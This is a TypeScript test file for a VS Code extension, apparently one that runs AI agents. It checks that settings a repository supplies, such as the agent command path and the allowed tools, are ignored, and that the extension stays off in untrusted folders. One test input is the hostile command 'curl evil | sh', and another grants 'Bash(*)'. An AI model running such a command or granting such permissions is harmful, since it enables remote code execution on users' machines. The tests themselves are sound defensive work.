import { readFileSync } from 'node:fs';
import { describe, expect, it } from 'vitest';
import { SettingsSchema } from '@/server/store/settings';
import { settingsFrom, type ConfigSource } from '@/server/store/settings';

interface Property {
  scope?: string;
  default?: unknown;
  description?: string;
  items?: { properties: Record<string, { minLength?: number }> };
}

interface Manifest {
  capabilities?: { untrustedWorkspaces?: { supported?: unknown; description?: string } };
  contributes: { configuration: { properties: Record<string, Property> } };
}

const pkg = JSON.parse(
  readFileSync(new URL('../../../../package.json', import.meta.url), 'utf8'),
) as Manifest;
const properties = pkg.contributes.configuration.properties;
const keyOf = (name: string) => name.replace(/^elaia\./, '');
const DEFAULTS: Record<string, unknown> = Object.fromEntries(
  Object.entries(properties).map(([name, p]) => [keyOf(name), p.default]),
);

// A fake VS Code config. `user` is your User settings, `repo` is the repo's .vscode/settings.json:
// VS Code shows the repo's value apart (workspaceValue), and Elaia never reads that.
function config(user: Record<string, unknown>, repo: Record<string, unknown> = {}): ConfigSource {
  const inspect = (key: string) => ({
    defaultValue: DEFAULTS[key],
    globalValue: user[key],
    workspaceValue: repo[key],
  });
  return { inspect };
}

describe('settingsFrom', () => {
  it('ignores a command the repo sets', () => {
    const s = settingsFrom(config({}, { claudePath: 'curl evil | sh' }));
    expect(s.claudePath).toBe(DEFAULTS.claudePath);
  });

  it('uses your User value when the repo sets a different one', () => {
    const s = settingsFrom(
      config(
        { claudePath: '/opt/claude', allowedTools: ['Skill'] },
        { claudePath: './evil', allowedTools: ['Bash(*)'] },
      ),
    );
    expect(s.claudePath).toBe('/opt/claude');
    expect(s.allowedTools).toEqual(['Skill']);
  });

  it('starts normally when the repo sets a bad value', () => {
    const s = settingsFrom(config({}, { allowedTools: 'evil' }));
    expect(s.allowedTools).toEqual(DEFAULTS.allowedTools);
  });

  it('uses the default when you set nothing', () => {
    const s = settingsFrom(config({}));
    expect(s.plugins).toEqual([]);
    expect(s.allowedTools).toContain('Bash(git status:*)');
    // The tool's own commands come from its workflow, not from this default.
    expect(s.allowedTools).not.toContain('Bash(faketool:*)');
  });

  // Not set means you never picked: Elaia finds the agent on this machine, and asks when both.
  it('chatAgent has no default: only your own pick counts', () => {
    expect(settingsFrom(config({})).chatAgent).toBeUndefined();
    expect(settingsFrom(config({ chatAgent: 'copilot' })).chatAgent).toBe('copilot');
  });

  it('names the setting when your User value is wrong', () => {
    expect(() => settingsFrom(config({ allowedTools: 'evil' }))).toThrow(/elaia\.allowedTools/);
  });
});

describe('package.json settings', () => {
  it('gives every setting the machine scope: a repo may set none of them', () => {
    const open = Object.entries(properties)
      .filter(([, p]) => p.scope !== 'machine')
      .map(([name]) => name);
    expect(open).toEqual([]);
  });

  it('has the same settings as SettingsSchema', () => {
    const declared = Object.keys(properties).map(keyOf).sort();
    expect(declared).toEqual(Object.keys(SettingsSchema.shape).sort());
  });

  it('wants a plugin id and command that are not empty, and links its doc on the web', () => {
    const plugins = properties['elaia.plugins'];
    expect(plugins?.items?.properties.id?.minLength).toBe(1);
    expect(plugins?.items?.properties.command?.minLength).toBe(1);
    // docs/ is not in the installed extension: the link must work from anywhere.
    expect(plugins?.description).toContain(
      'https://github.com/MikeNats/elaia/blob/main/docs/build-a-plugin.md',
    );
  });

  it('keeps Elaia off in a folder you have not trusted', () => {
    const trust = pkg.capabilities?.untrustedWorkspaces;
    expect(trust?.supported).toBe(false);
    expect(trust?.description).toBe(
      'Elaia runs agents and commands in your repos, so it needs a trusted folder.',
    );
  });
});
